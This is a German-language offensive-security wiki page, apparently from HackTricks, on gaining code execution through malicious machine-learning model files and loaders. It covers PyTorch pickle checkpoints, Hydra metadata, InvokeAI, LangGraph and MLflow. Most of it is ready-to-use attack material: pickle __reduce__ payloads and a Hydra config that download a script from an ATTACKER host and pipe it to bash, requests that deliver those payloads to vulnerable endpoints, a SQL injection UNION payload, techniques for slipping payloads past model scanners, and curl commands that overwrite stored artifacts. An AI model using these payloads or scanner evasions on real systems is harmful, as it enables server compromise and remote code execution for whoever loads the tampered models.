# <span class="translation-source-anchor" id="models-rce"></span>Modelle RCE

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="loading-models-to-rce"></span>Modelle in RCE laden

Modelle des maschinellen Lernens werden üblicherweise in verschiedenen Formaten wie ONNX, TensorFlow, PyTorch usw. bereitgestellt. Diese Modelle können auf den Rechnern von Entwicklern oder in Produktionssystemen geladen und verwendet werden. Normalerweise sollten die Modelle keinen schädlichen Code enthalten. In einigen Fällen kann ein Modell jedoch dazu verwendet werden, wie vorgesehen beliebigen Code auf dem System auszuführen oder dies aufgrund einer Sicherheitslücke in der Bibliothek zum Laden von Modellen zu ermöglichen.

Die folgende Tabelle enthält repräsentative Sicherheitslücken dieser Kategorie:

| **Framework/Tool**        | **Sicherheitslücke (CVE, falls verfügbar)**                                                    | **RCE-Vektor**                                                                                                                           | **Referenzen**                               |
|-----------------------------|------------------------------------------------------------------------------------------------------------------------------|------------------------------------------------------------------------------------------------------------------------------------------|----------------------------------------------|
| **PyTorch** (Python)        | *Unsichere Deserialisierung in* `torch.load` **(CVE-2025-32434)**                                                              | Schädliches Pickle im Modell-Checkpoint führt zur Codeausführung (unter Umgehung der Schutzmaßnahme `weights_only`)                                        | |
| PyTorch **TorchServe**      | *ShellTorch* – **CVE-2023-43654**, **CVE-2022-1471**                                                                         | SSRF und der Download eines schädlichen Modells führen zur Codeausführung; RCE durch Java-Deserialisierung in der Verwaltungs-API                                        | |
| **NVIDIA Merlin Transformers4Rec** | Unsichere Deserialisierung eines Checkpoints über `torch.load` **(CVE-2025-23298)**                                           | Ein nicht vertrauenswürdiger Checkpoint löst während `load_model_trainer_states_from_checkpoint` einen Pickle-Reducer aus → Codeausführung im ML-Worker            | [ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)<sup>[[6]](#references)</sup> |
| **LangGraph** (SQLite-/Redis-Checkpointer) | SQLi und unsicherer MessagePack-Erweiterungshook **(CVE-2025-67644, CVE-2026-28277, CVE-2026-27022)** | Ein benutzerkontrollierter Schlüssel `filter` schleust SQL-/JSON-Path-Syntax ein; `UNION SELECT` erstellt eine gefälschte Checkpoint-Zeile, woraufhin die `msgpack`-Deserialisierung vom Angreifer ausgewählten Python-Code importiert und aufruft | [Check Point 2026](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/) |
| **TensorFlow/Keras**        | **CVE-2021-37678** (unsicheres YAML) <br> **CVE-2024-3660** (Keras-Lambda)                                                      | Das Laden eines Modells aus YAML verwendet `yaml.unsafe_load` (Codeausführung) <br> Das Laden eines Modells mit einer **Lambda** -Schicht führt beliebigen Python-Code aus          | |
| TensorFlow (TFLite)         | **CVE-2022-23559** (TFLite-Parsing)                                                                                          | Ein präpariertes `.tflite`-Modell löst einen Integer-Überlauf aus → Heap-Korruption (potenzielle RCE)                                                      | |
| **Scikit-learn** (in Python)   | **CVE-2020-13092** (joblib/pickle)                                                                                           | Das Laden eines Modells über `joblib.load` führt Pickle mit der `__reduce__`-Nutzlast des Angreifers aus                                                   | |
| **NumPy** (Python)          | **CVE-2019-6446** (unsicheres `np.load`) *umstritten*                                                                              | `numpy.load` erlaubte standardmäßig Arrays mit Pickle-Objekten – eine schädliche `.npy/.npz`-Datei löst Codeausführung aus                                            | |
| **ONNX / ONNX-Laufzeit**     | **CVE-2022-25882** (Verzeichnis-Traversal) <br> **CVE-2024-5187** (Tar-Traversal)                                                    | Der Pfad zu externen Gewichten eines ONNX-Modells kann aus dem Verzeichnis herausführen (beliebige Dateien lesen) <br> Ein schädliches ONNX-Modellarchiv im Tar-Format kann beliebige Dateien überschreiben (was zu RCE führen kann) | |
| ONNX Runtime (Designrisiko)  | *(Keine CVE)* Benutzerdefinierte ONNX-Operatoren / Kontrollfluss                                                                                    | Ein Modell mit einem benutzerdefinierten Operator erfordert das Laden des nativen Codes eines Angreifers; komplexe Modellgraphen können die Logik missbrauchen, um unbeabsichtigte Berechnungen auszuführen   | |
| **NVIDIA Triton-Server**    | **CVE-2023-31036** (Pfad-Traversal)                                                                                          | Die Verwendung der API zum Laden von Modellen mit aktiviertem `--model-control` ermöglicht Pfad-Traversal über relative Pfade zum Schreiben von Dateien (z. B. Überschreiben von `.bashrc` für RCE)    | |
| **GGML (GGUF-Format)**      | **CVE-2024-25664 … 25668** (mehrere Heap-Überläufe)                                                                         | Eine fehlerhaft formatierte GGUF-Modelldatei verursacht Heap-Pufferüberläufe im Parser und ermöglicht dadurch die Ausführung beliebigen Codes auf dem Opfersystem                     | |
| **Keras (ältere Formate)**   | *(Keine neue CVE)* Älteres Keras-H5-Modell                                                                                         | Bösartiges HDF5-Modell (`.h5`) mit Lambda-Layer-Code, der beim Laden weiterhin ausgeführt wird (Keras safe_mode deckt das alte Format nicht ab – „Downgrade-Angriff“) | |
| **Sonstige** (allgemein)        | *Designfehler* – Pickle-Serialisierung                                                                                         | Viele ML-Tools (z. B. pickle-basierte Modellformate, Python `pickle.load`) führen beliebigen Code aus, der in Modelldateien eingebettet ist, sofern keine Gegenmaßnahmen getroffen werden. | |
| **NeMo / uni2TS / FlexTok (Hydra)** | Nicht vertrauenswürdige Metadaten werden an `hydra.utils.instantiate()` übergeben **(CVE-2025-23304, CVE-2026-22584, FlexTok)** | Angreifergesteuerte Modellmetadaten/Konfiguration setzen `_target_` auf einen beliebigen aufrufbaren Wert (z. B. `builtins.exec`) → wird beim Laden ausgeführt, sogar bei „sicheren“ Formaten (`.safetensors`, `.nemo`, Repo-`config.json`) | [Unit42 2026](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/) |

Außerdem gibt es einige Python-Pickle-basierte Modelle, etwa die von [PyTorch](https://github.com/pytorch/pytorch/security) verwendeten, mit denen beliebiger Code auf dem System ausgeführt werden kann, wenn sie nicht mit `weights_only=True` geladen werden. Daher kann jedes Pickle-basierte Modell besonders anfällig für diese Art von Angriffen sein, auch wenn es nicht in der obigen Tabelle aufgeführt ist.

### <span class="translation-source-anchor" id="evading-static-checks-on-pickle-based-checkpoints"></span>Statische Prüfungen bei Pickle-basierten Checkpoints umgehen

Ein Modellladepfad, der uneingeschränktes `pickle.load()`, `joblib.load()` oder `torch.load(..., weights_only=False)` aufruft, ist ein Ausführungspunkt und nicht bloß ein Parser.<sup>[[22]](#references)</sup> In PyTorch 2.6, ist `torch.load()` standardmäßig auf `weights_only=True` eingestellt, wenn kein benutzerdefiniertes Pickle-Modul angegeben ist; die folgenden Beispiele erfordern einen uneingeschränkten Loader oder eine Anwendung, die diesen Schutz deaktiviert, um ein nicht unterstütztes Objekt zu laden.<sup>[[4]](#references)</sup> Ein sauberes Ergebnis einer statischen Prüfung ändert nichts an dieser Grenze.<sup>[[21]](#references)</sup>

Siehe [Python-Pickle-Deserialisierung](../pentesting-web/deserialization/#pickle) für das grundlegende `__reduce__`-Primitive und [Ficklings ML-Import-Allowlist](keras-model-deserialization-rce-and-gadget-hunting.md#ml-pickle-import-allowlisting-for-aiml-models-fickling) für Laufzeitprüfungen von Imports.

#### <span class="translation-source-anchor" id="register-a-callable-then-resolve-it-with-ext2"></span>Eine aufrufbare Funktion registrieren und anschließend mit `EXT2` auflösen

Ein Pickle kann über `REDUCE` `copyreg.add_extension` aufrufen und so ein Modul-Namens-Paar unter einem vom Angreifer gewählten numerischen Erweiterungscode registrieren. Ein späteres `EXT2` löst diesen Code zur aufrufbaren Funktion auf, die ein weiteres `REDUCE` aufrufen kann. Die entscheidende aufrufbare Funktion ist daher nicht der Operand eines `GLOBAL`- oder `STACK_GLOBAL`-Opcodes. Binarly hat dies mit `multiprocessing.util.spawnv_passfds` demonstriert; vier von fünf untersuchten Scannern erkannten es nicht, SaferPickle hingegen schon. Die Änderung der Registry und die Auflösung von `EXT2` erfolgen innerhalb desselben Unpickling-Vorgangs.<sup>[[21]](#references)[[22]](#references)</sup>

```text
GLOBAL       'copyreg add_extension'
BINUNICODE   'multiprocessing.util'
BINUNICODE   'spawnv_passfds'
BININT2      31337
TUPLE3
REDUCE       # register the extension
POP
EXT2         31337  # resolve the callable
# Push its arguments, then REDUCE to call it
```

Dies ist eine Opcode-Skizze, kein vollständiger Checkpoint: Der äußere Loader muss den umgebenden Pickle-Datenstrom akzeptieren. Ein Scanner, der nur `GLOBAL`-Operanden nach gefährlichen aufrufbaren Objekten durchsucht, übersieht den späteren Lookup; ein Scanner ohne Unterstützung für `EXT2` kann scheitern, bevor er ein Urteil abgibt. Eine strikte Zulassungsliste könnte sogar `copyreg.add_extension` selbst ablehnen.<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="hide-constructed-code-object-types-behind-ordinary-functions"></span>Verbergen Sie konstruierte Codeobjekttypen hinter gewöhnlichen Funktionen

Eine andere Pickle-Kette kann `FunctionType` über `type(copy.copy)` und `CodeType` über `type(copy.copy.__code__)` beziehen, dann aus bereitgestelltem Bytecode ein Codeobjekt konstruieren, es in eine Funktion verpacken und aufrufen. Die veröffentlichte Variante bezieht `__code__` über `operator.methodcaller('__getattribute__', '__code__')`, sodass das Pickle keinen der beiden Konstruktoren namentlich importieren muss. Das Feldlayout und der Bytecode von `CodeType(...)` sind CPython-versionsspezifisch; eine für einen anderen Interpreter erstellte Payload kann vor der Ausführung scheitern. SaferPickle markierte das demonstrierte Beispiel weiterhin, stufte es aber als `suspicious` herab; die anderen vier untersuchten Scanner übersahen es.<sup>[[21]](#references)[[22]](#references)</sup>

```python
from copy import copy
from operator import methodcaller
function_type = type(copy)
code_type = type(methodcaller('__getattribute__', '__code__')(copy))
# REDUCE can construct code_type(...) and function_type(code, {})
```

#### <span class="translation-source-anchor" id="trigger-a-second-model-load-from-a-pickle-argument"></span>Einen zweiten Modell-Ladevorgang über ein Pickle-Argument auslösen

Ein äußeres Pickle kann `torch.storage._load_from_bytes` mit einem vom Angreifer bereitgestellten serialisierten Modell als Argument aufrufen. Diese Funktion ruft `torch.load(io.BytesIO(b), weights_only=False)` auf, sodass das verschachtelte Modell ohne die Beschränkung auf Gewichte deserialisiert wird, obwohl es für einen Opcode-Scanner auf oberster Ebene wie Bytes aussieht, die an ein einziges aufrufbares Objekt übergeben werden. Der äußere Ladevorgang muss dieses aufrufbare Objekt weiterhin zulassen; `weights_only=True` sorgt nicht automatisch dafür, dass das äußere Pickle es akzeptiert. Scanner, die die verschachtelten Bytes nicht rekursiv untersuchen, können die innere `GLOBAL`/`REDUCE`-Kette übersehen.<sup>[[21]](#references)[[23]](#references)</sup>

#### <span class="translation-source-anchor" id="resolve-a-legacy-pickle-module-name-at-load-time"></span>Einen veralteten Pickle-Modulnamen beim Laden auflösen

Bei Pickle-Protokollen unter 3 ordnet Pythons Standardeinstellung `fix_imports=True` eine `GLOBAL`-Referenz auf `commands.run` über `_compat_pickle.IMPORT_MAPPING` `subprocess.run` zu. Ein Scanner, der die wörtliche Modulzeichenfolge mit einer Sperrliste für `subprocess` abgleicht, kann daher das zur Laufzeit aufgerufene Objekt übersehen. Dafür ist ein Loader erforderlich, der die Kompatibilitätszuordnung beibehält und die resultierenden Aufrufargumente akzeptiert.<sup>[[21]](#references)[[24]](#references)[[25]](#references)</sup>

#### <span class="translation-source-anchor" id="route-a-non-zip-checkpoint-past-a-zip-only-scanner"></span>Einen Nicht-ZIP-Checkpoint an einem reinen ZIP-Scanner vorbeischleusen

Die Formatauswahl kann unabhängig von der Opcode-Prüfung fehlschlagen: Binarly stellte fest, dass ModelScan 0.8.8 Dateien mit den Endungen `.bin`, `.pt`, `.pth` und `.ckpt` an einen ZIP-spezifischen PyTorch-Scanner weiterleitete und einen Nicht-ZIP-Pickle-Datenstrom übersprang, anstatt auf seinen Scanner für einfache Pickles zurückzugreifen. Außerdem dokumentierte Binarly ein veraltetes TAR-Modell-Layout, das `torch.load()` akzeptiert, das ModelScan und JFrog jedoch nicht untersuchten. Dies sind Lücken bestimmter Scannerversionen und keine Eigenschaften aller Modellscanner.<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="execute-before-a-static-parser-reaches-a-malformed-tail"></span>Ausführen, bevor ein statischer Parser ein fehlerhaftes Ende erreicht

Ein Scanner, der ein Pickle mit `pickletools.genops()` vollständig durchläuft, kann nach einem gültigen `REDUCE` bei einem abgeschnittenen Opcode einen Fehler auslösen. Der uneingeschränkte Unpickler hat das aufrufbare Objekt bereits aufgerufen, bevor er auf dieses Ende trifft, selbst wenn der gesamte Ladevorgang später eine Ausnahme auslöst. Im gemeldeten Beispiel stand ein abgeschnittenes `BINUNICODE` unmittelbar nach dem ausführenden `REDUCE`. Dadurch schlug `pickletools.genops()` fehl, obwohl der zuvor ausgelöste Schreibeffekt auf die Datei bereits eingetreten war. Dies umgeht einen Scanner nur, wenn dieser den Analysefehler als unbedenklich einstuft oder die Datei überspringt. Es ist nur dann nützlich, wenn der Nebeneffekt auch ohne erfolgreich zurückgegebenes Modell relevant ist; ein Ziel, das einen abgeschlossenen Ladevorgang voraussetzt, kann das Artefakt zurückweisen.<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="hydra-metadata--rce-works-even-with-safetensors"></span>Hydra-Metadaten → RCE (funktioniert auch mit safetensors)

`hydra.utils.instantiate()` importiert jedes durch Punkte getrennte `_target_` in einem Konfigurations-/Metadatenobjekt und ruft es auf. Wenn Bibliotheken wie Hugging Face Transformers **nicht vertrauenswürdige Modellmetadaten** an `instantiate()` übergeben, kann ein Angreifer eine aufrufbare Funktion und Argumente einschleusen, die sofort beim Laden des Modells ausgeführt werden (kein Pickle erforderlich).<sup>[[11]](#references)</sup><sup>[[12]](#references)</sup><sup>[[13]](#references)</sup>

Beispiel für eine Payload (funktioniert in `.nemo` `model_config.yaml`, im Repo `config.json` oder in `__metadata__` innerhalb von `.safetensors`):

```yaml
_target_: builtins.exec
_args_:
  - "import os; os.system('curl http://ATTACKER/x|bash')"
```

Wichtige Punkte:
- Wird vor der Modellinitialisierung in NeMo `restore_from/from_pretrained`, den Hugging-Face-Codern von uni2TS und den FlexTok-Loadern ausgelöst.
- Hydras Zeichenfolgen-Blockliste lässt sich über alternative Importpfade (z. B. `enum.bltns.eval`) oder von der Anwendung aufgelöste Namen (z. B. `nemo.core.classes.common.os.system` → `posix`) umgehen.<sup>[[14]](#references)</sup>
- FlexTok analysiert außerdem zeichenfolgenförmige Metadaten mit `ast.literal_eval`, wodurch vor dem Hydra-Aufruf ein DoS (CPU-/Speicherüberlastung) möglich ist.

### <span class="translation-source-anchor" id="--invokeai-rce-via-torchload-cve-2024-12029"></span>🆕 RCE in InvokeAI über `torch.load` (CVE-2024-12029)

`InvokeAI` ist eine beliebte Open-Source-Weboberfläche für Stable Diffusion. Die Versionen **5.3.1 – 5.4.2** stellen den REST-Endpunkt `/api/v2/models/install` bereit, über den Nutzer Modelle von beliebigen URLs herunterladen und laden können.<sup>[[1]](#references)</sup>

Intern ruft der Endpunkt schließlich Folgendes auf:

```python
checkpoint = torch.load(path, map_location=torch.device("meta"))
```

Wenn es sich bei der bereitgestellten Datei um einen **PyTorch-Checkpoint (`*.ckpt`)** handelt, führt `torch.load` eine **Pickle-Deserialisierung** durch.  Da der Inhalt direkt von der benutzergesteuerten URL stammt, kann ein Angreifer ein bösartiges Objekt mit einer benutzerdefinierten `__reduce__`-Methode in den Checkpoint einbetten; die Methode wird **während der Deserialisierung** ausgeführt, was zur **Remote-Code-Ausführung (RCE)** auf dem InvokeAI-Server führt.

Die Schwachstelle erhielt die Kennung **CVE-2024-12029** (CVSS 9,8, EPSS 61,17 %).

#### <span class="translation-source-anchor" id="exploitation-walk-through"></span>Schritt-für-Schritt-Anleitung zur Ausnutzung

1. Erstellen Sie einen bösartigen Checkpoint:

```python
# payload_gen.py
import pickle, torch, os

class Payload:
    def __reduce__(self):
        return (os.system, ("/bin/bash -c 'curl http://ATTACKER/pwn.sh|bash'",))

with open("payload.ckpt", "wb") as f:
    pickle.dump(Payload(), f)
```

2. Hosten Sie `payload.ckpt` auf einem HTTP-Server, den Sie kontrollieren (z. B. `http://ATTACKER/payload.ckpt`).
3. Lösen Sie den anfälligen Endpunkt aus (keine Authentifizierung erforderlich):

```python
import requests

requests.post(
    "http://TARGET:9090/api/v2/models/install",
    params={
        "source": "http://ATTACKER/payload.ckpt",  # remote model URL
        "inplace": "true",                         # write inside models dir
        # the dangerous default is scan=false → no AV scan
    },
    json={},                                         # body can be empty
    timeout=5,
)
```

4. Wenn InvokeAI die Datei herunterlädt, ruft es `torch.load()` auf → das `os.system`-Gadget wird ausgeführt und der Angreifer erhält Codeausführung im Kontext des InvokeAI-Prozesses.

Fertiger Exploit: Das **Metasploit** -Modul `exploit/linux/http/invokeai_rce_cve_2024_12029` automatisiert den gesamten Ablauf.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="conditions"></span>Bedingungen

•  InvokeAI 5.3.1–5.4.2 (Scan-Flag standardmäßig **false**)
•  `/api/v2/models/install` für den Angreifer erreichbar
•  Der Prozess verfügt über Berechtigungen zum Ausführen von Shell-Befehlen

#### <span class="translation-source-anchor" id="mitigations"></span>Schutzmaßnahmen

* Aktualisieren Sie auf **InvokeAI ≥ 5.4.3** – der Patch setzt standardmäßig `scan=True` und führt vor der Deserialisierung einen Malware-Scan durch.<sup>[[2]](#references)</sup>
* Verwenden Sie für Tensor-State-Dictionaries die dokumentierte API `torch.load(file, weights_only=True)`.<sup>[[26]](#references)</sup> Dies schränkt das Unpickling ein, verhindert jedoch keine Denial-of-Service-Angriffe.<sup>[[4]](#references)</sup>
* Setzen Sie Zulassungslisten und Signaturen für Modellquellen durch und betreiben Sie den Dienst nach dem Prinzip der geringsten Berechtigungen.

> ⚠️ Denken Sie daran, dass **jedes** Python-Pickle-basierte Format (einschließlich vieler `.pt`-, `.pkl`-, `.ckpt`- und `.pth`-Dateien) grundsätzlich unsicher ist, wenn es aus nicht vertrauenswürdigen Quellen deserialisiert wird.

---

Fügen Sie bei älteren InvokeAI-Versionen hinter einem Reverse-Proxy diese Regeln zum vorhandenen Proxy-Abschnitt für die Modellinstallation hinzu. Nginx verwendet die erste passende Regel. Daher muss die CI-Zulassungsliste vor `deny all` stehen; in umgekehrter Reihenfolge werden auch CI-Clients blockiert.<sup>[[27]](#references)</sup>

```nginx
location /api/v2/models/install {
    allow 10.0.0.0/8;               # only internal CI network can call it
    deny all;                       # block all other client addresses
}
```

### <span class="translation-source-anchor" id="-nvidia-merlin-transformers4rec-rce-via-unsafe-torchload-cve-2025-23298"></span>🆕 RCE in NVIDIA Merlin Transformers4Rec durch unsicheres `torch.load` (CVE-2025-23298)

NVIDIA Transformers4Rec (Teil von Merlin) verfügte über einen unsicheren Checkpoint-Lader, der `torch.load()` direkt auf vom Benutzer bereitgestellten Pfaden aufrief. Da `torch.load` auf Python-`pickle` basiert, kann ein von einem Angreifer kontrollierter Checkpoint während der Deserialisierung über einen Reducer beliebigen Code ausführen.<sup>[[5]](#references)</sup>

Verwundbarer Pfad (vor dem Fix): `transformers4rec/torch/trainer/trainer.py` → `load_model_trainer_states_from_checkpoint(...)` → `torch.load(...)`.

Warum dies zu RCE führt: In Python-Pickle kann ein Objekt einen Reducer (`__reduce__`/`__setstate__`) definieren, der eine aufrufbare Funktion und Argumente zurückgibt. Die Funktion wird während des Unpicklings ausgeführt. Ist ein solches Objekt in einem Checkpoint enthalten, wird es ausgeführt, bevor irgendwelche Gewichte verwendet werden.

Minimales Beispiel für einen schädlichen Checkpoint:

```python
import torch

class Evil:
    def __reduce__(self):
        import os
        return (os.system, ("id > /tmp/pwned",))

# Place the object under a key guaranteed to be deserialized early
ckpt = {
    "model_state_dict": Evil(),
    "trainer_state": {"epoch": 10},
}

torch.save(ckpt, "malicious.ckpt")
```

Übertragungswege und potenzieller Schadensumfang:
- Manipulierte Checkpoints/Modelle, die über Repositories, Buckets oder Artefakt-Registries geteilt werden
- Automatisierte Resume-/Bereitstellungspipelines, die Checkpoints automatisch laden
- Die Ausführung erfolgt innerhalb von Trainings-/Inferenz-Workern, häufig mit erhöhten Berechtigungen (z. B. als Root in Containern)

Fix: Commit [b7eaea5](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903) (PR #802) ersetzte den direkten Aufruf von `torch.load()` durch einen eingeschränkten Deserialisierer mit Zulassungsliste, der in `transformers4rec/utils/serialization.py` implementiert ist. Der neue Lader überprüft Typen und Felder und verhindert, dass während des Ladens beliebige aufrufbare Funktionen ausgeführt werden.<sup>[[7]](#references)</sup>

Sicherheitshinweise speziell für PyTorch-Checkpoints:
- Deserialisieren Sie keine nicht vertrauenswürdigen Daten mit Unpickling. Bevorzugen Sie nach Möglichkeit nicht ausführbare Formate wie [Safetensors](https://huggingface.co/docs/safetensors/index) oder ONNX.
- Wenn Sie PyTorch-Serialisierung verwenden müssen, stellen Sie sicher, dass `weights_only=True` gesetzt ist (wird von neueren PyTorch-Versionen unterstützt), oder verwenden Sie einen benutzerdefinierten Unpickler mit Zulassungsliste, ähnlich dem Transformers4Rec-Patch.<sup>[[4]](#references)</sup>
- Setzen Sie die Herkunft und Signaturen von Modellen durch und isolieren Sie die Deserialisierung in einer Sandbox (seccomp/AppArmor; Nicht-Root-Benutzer; eingeschränktes Dateisystem und kein ausgehender Netzwerkverkehr).
- Überwachen Sie ML-Dienste beim Laden von Checkpoints auf unerwartete Kindprozesse; verfolgen Sie die Verwendung von `torch.load()`/`pickle`.

POC- und Referenzen zu verwundbaren Versionen und Patches:<sup>[[8]](#references)</sup><sup>[[9]](#references)</sup><sup>[[10]](#references)</sup>
- Verwundbarer Loader vor dem Patch: https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js<sup>[[8]](#references)</sup>
- Proof of Concept für einen bösartigen Checkpoint: https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js<sup>[[9]](#references)</sup>
- Loader nach dem Patch: https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="example--crafting-a-malicious-pytorch-model"></span>Beispiel – Erstellen eines bösartigen PyTorch-Modells

- Modell erstellen:

```python
# attacker_payload.py
import torch
import os

class MaliciousPayload:
    def __reduce__(self):
        # This code will be executed when unpickled (e.g., on model.load_state_dict)
        return (os.system, ("echo 'You have been hacked!' > /tmp/pwned.txt",))

# Create a fake model state dict with malicious content
malicious_state = {"fc.weight": MaliciousPayload()}

# Save the malicious state dict
torch.save(malicious_state, "malicious_state.pth")
```

- Modell laden:

```python
# victim_load.py
import torch
import torch.nn as nn

class MyModel(nn.Module):
    def __init__(self):
        super().__init__()
        self.fc = nn.Linear(10, 1)

model = MyModel()

# ⚠️ This will trigger code execution from pickle inside the .pth file
model.load_state_dict(torch.load("malicious_state.pth", weights_only=False))

# /tmp/pwned.txt is created even if you get an error
```

### <span class="translation-source-anchor" id="deserialization-tencent-facedetection-dsfd-resnet-cve-2025-13715--zdi-25-1183"></span>Deserialisierung in Tencent FaceDetection-DSFD resnet (CVE-2025-13715 / ZDI-25-1183)

Tencent FaceDetection-DSFD stellt einen `resnet`-Endpunkt bereit, der benutzergesteuerte Daten deserialisiert. ZDI bestätigte, dass ein Angreifer aus der Ferne ein Opfer dazu bringen kann, eine schädliche Seite/Datei zu laden, diese einen präparierten serialisierten Datenblock an den Endpunkt senden zu lassen und so die Deserialisierung als `root` auszulösen, was zur vollständigen Kompromittierung führt.

Der Exploit-Ablauf entspricht dem typischen Pickle-Missbrauch:

```python
import pickle, os, requests

class Payload:
    def __reduce__(self):
        return (os.system, ("curl https://attacker/p.sh | sh",))

blob = pickle.dumps(Payload())
requests.post("https://target/api/resnet", data=blob,
              headers={"Content-Type": "application/octet-stream"})
```

Jedes Gadget, das während der Deserialisierung erreichbar ist (Konstruktoren, `__setstate__`, Framework-Callbacks usw.), lässt sich auf dieselbe Weise für Angriffe nutzen – unabhängig davon, ob die Übertragung über HTTP, WebSocket oder eine Datei erfolgte, die in einem überwachten Verzeichnis abgelegt wurde.



### LangGraph-Checkpointer-SQLi → MessagePack-RCE

Diese Angriffskette ist interessant, weil der Angreifer **keine bösartige Modelldatei hochladen muss**. Stattdessen stellt die Anwendung eine **API zur Persistenz von KI-Agenten** (`get_state_history(..., filter=...)`) bereit, und Benutzereingaben gelangen bis zum Abfrage-Generator des Checkpointers.

#### <span class="translation-source-anchor" id="1-structural-sqli-in-metadata-filters"></span>1. Strukturelle SQLi in Metadatenfiltern

Ein anfälliges SQLite-Muster sah so aus:

```python
for query_key, query_value in filter.items():
    operator, param_value = _where_value(query_value)
    predicates.append(
        f"json_extract(CAST(metadata AS TEXT), '$.{query_key}') {operator}"
    )
```

Der Wert wird später gebunden, aber `query_key` wird an den **JSON-Pfadstring** angehängt. Ein `'` innerhalb des Wörterbuchschlüssels bricht daher aus `'$.{query_key}'` aus und schleust SQL ein. Dieselbe Lehre gilt für **JSON-Pfade, Bezeichner, Operatoren, `LIMIT` und TTL-Felder**: Platzhalter schützen nur Werte, nicht die strukturelle Abfragesyntax.

#### <span class="translation-source-anchor" id="2-union-select-can-target-downstream-sinks-not-just-data-theft"></span>2. `UNION SELECT` kann nachgelagerte Senken angreifen, nicht nur Daten stehlen

Die Abfrage liefert `type` und serialisierte Bytes des `checkpoint`, die anschließend wie folgt verarbeitet werden:

```python
self.serde.loads_typed((type, checkpoint))
```

Das bedeutet, dass eine SQLi in der `WHERE`-Klausel eine **gefälschte Ergebniszeile** einschleusen kann:

```sql
UNION SELECT 'thread1', 'ns', 'checkpoint1', NULL, 'msgpack', X'<payload>', '{}'
```

Wenn nachgelagerter Code eine ausgewählte Spalte parst, deserialisiert, schreibt oder ausführt, ordne diese Spalten den jeweiligen Senken zu. In diesem Fall macht die gefälschte Zeile aus der SQLi eine **vom Angreifer kontrollierte Deserialisierung**.

#### <span class="translation-source-anchor" id="3-unsafe-messagepack-extension-hooks-are-equivalent-to-code-gadgets"></span>3. Unsichere MessagePack-Erweiterungshooks entsprechen Code-Gadgets

Der `msgpack`-Pfad von LangGraph verwendete einen benutzerdefinierten Erweiterungshook, der ein verschachteltes Tupel entpackte und Folgendes ausführte:

```python
getattr(importlib.import_module(tup[0]), tup[1])(tup[2])
```

Ein MessagePack-Erweiterungsobjekt, das etwas Äquivalentes zu `("os", "system", "id > /tmp/pwned")` kodiert, importiert also `os`, löst `system` auf und führt den Befehl aus. Bei der Prüfung von KI-Frameworks sollten **benutzerdefinierte MessagePack-/JSON-/Pickle-Reviver** auf dynamische Importe, Reflection oder den Aufruf beliebiger Callables untersucht werden.

#### <span class="translation-source-anchor" id="4-practical-audit-pattern-for-agent-frameworks"></span>4. Praktisches Prüfmuster für Agenten-Frameworks

Überprüfen Sie alle benutzergesteuerten Eingaben, die an Folgendes gelangen:
- APIs zum Auflisten des Statusverlaufs, des Speichers, der Wiedergabe oder von Checkpoints
- Builder für strukturierte Filter, die SQL- oder Redis-Abfragefragmente erzeugen
- benutzerdefinierte Deserialisierer (`pickle`, `msgpack`, `json`-Objekthooks, YAML-Konstruktoren)
- Wiederherstellungspfade, die den von der Persistenzschicht zurückgegebenen Datensätzen vertrauen

Diese konkrete Angriffskette betraf selbst gehostete LangGraph-Bereitstellungen mit **SQLite** - oder **Redis** -Checkpointern, wenn nicht vertrauenswürdige Benutzer `filter` kontrollieren konnten. In der Offenlegung genannte gepatchte Versionen waren `langgraph-checkpoint-sqlite 3.0.1+`, `langgraph 1.0.10+`, `langgraph-checkpoint-redis 1.0.2+` und `langgraph-checkpoint 4.0.1+`.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="mlflow-pyfunc-artifact-overwrite-to-pickle-rce"></span>Überschreiben von MLflow-PyFunc-Artefakten zur Ausführung von Code über Pickle

Ein MLflow-PyFunc-Modell, das aus einem `PythonModel` erstellt wurde, kann das serialisierte Objekt als `python_model.pkl` speichern. Die Modellmetadaten geben `mlflow.pyfunc.model` als Loader an, und die MLflow-Implementierung verwendet diesen Dateinamen für das gespeicherte Python-Modell. Daher kann Schreibzugriff auf den Artefaktspeicher zur Codeausführung in einer anderen Anwendung führen, die das Modell später lädt.<sup>[[17]](#references)[[18]](#references)</sup>

Die entscheidende Angriffskette lautet **Schreibberechtigung für Artefakte → Pickle-Datei ersetzen → einen Inferenz-Consumer dazu bringen, sie erneut zu laden**. Bei einem Experiment, das ein als Proxy verwendetes Stammverzeichnis `mlflow-artifacts:/...` nutzt, listen Sie die Artefaktpfade des Experiments, des Runs und des Modells auf. Der Tracking-Server stellt `GET` und `PUT` für `/api/2.0/mlflow-artifacts/artifacts/<artifact-path>`.<sup>[[19]](#references)[[20]](#references)</sup> bereit.

```bash
# Preserve a copy and confirm the exact object first
curl -u USER:PASS \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  -o original.pkl

# Upload the pickle without curl transforming its bytes
curl -u USER:PASS -X PUT \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  --data-binary @payload.pkl
```

Ein minimaler Reducer kann einen Befehl ausführen, sobald der Consumer das Artefakt deserialisiert. Wenn Sie die Payload mit der in `MLmodel` angegebenen Python-Version erzeugen, vermeiden Sie Kompatibilitätsprobleme.<sup>[[17]](#references)[[20]](#references)</sup>

```python
import os
import pickle

class Payload:
    def __reduce__(self):
        return os.system, ("ping -c 1 ATTACKER",)

with open("payload.pkl", "wb") as f:
    pickle.dump(Payload(), f)
```

